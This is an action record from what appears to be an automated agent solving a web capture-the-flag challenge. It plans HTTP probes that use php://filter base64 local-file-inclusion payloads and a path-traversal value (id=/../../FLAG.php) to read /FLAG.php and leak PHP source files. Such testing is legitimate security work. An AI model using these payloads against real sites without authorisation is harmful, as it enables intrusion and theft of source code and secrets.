# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 

## Params

```json
{"@action":"tool_compose","identifier":"probe_page_wrapper_and_direct_files","next_movements":[{"id":"probe_posts_dir_listing","op":"done"},{"id":"probe_alt_param_names","op":"done"},{"id":"probe_sensitive_files","op":"doing"},{"id":"probe_other_pages_params","op":"doing"},{"content":"验证 post.php?page= 参数是否绕过 basename 做原始 include","id":"probe_page_raw_include","op":"add"}],"tool_compose_payload":"[{\"call_id\":\"page_php_filter\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试 post.php?page=php://filter/convert.base64-encode/resource=/FLAG.php 验证 page 参数是否绕过 basename 做原始 include\",\"depends_on\":[],\"allow_failure\":false},{\"call_id\":\"direct_config_php\",\"tool_name\":\"do_http_request\",\"call_intent\":\"直接访问 /config.php 看源码是否泄露 include 逻辑\",\"depends_on\":[],\"allow_failure\":true},{\"call_id\":\"direct_header_php\",\"tool_name\":\"do_http_request\",\"call_intent\":\"直接访问 /header.php 或 /functions.php 寻找源码\",\"depends_on\":[],\"allow_failure\":true},{\"call_id\":\"about_page_param\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试 about.php?page=php://filter/convert.base64-encode/resource=/FLAG.php\",\"depends_on\":[],\"allow_failure\":true},{\"call_id\":\"id_dotphp_bypass\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试 id=/../../FLAG.php 用 packet 模式发送未编码绝对路径穿越组合\",\"depends_on\":[],\"allow_failure\":true}]"}
```

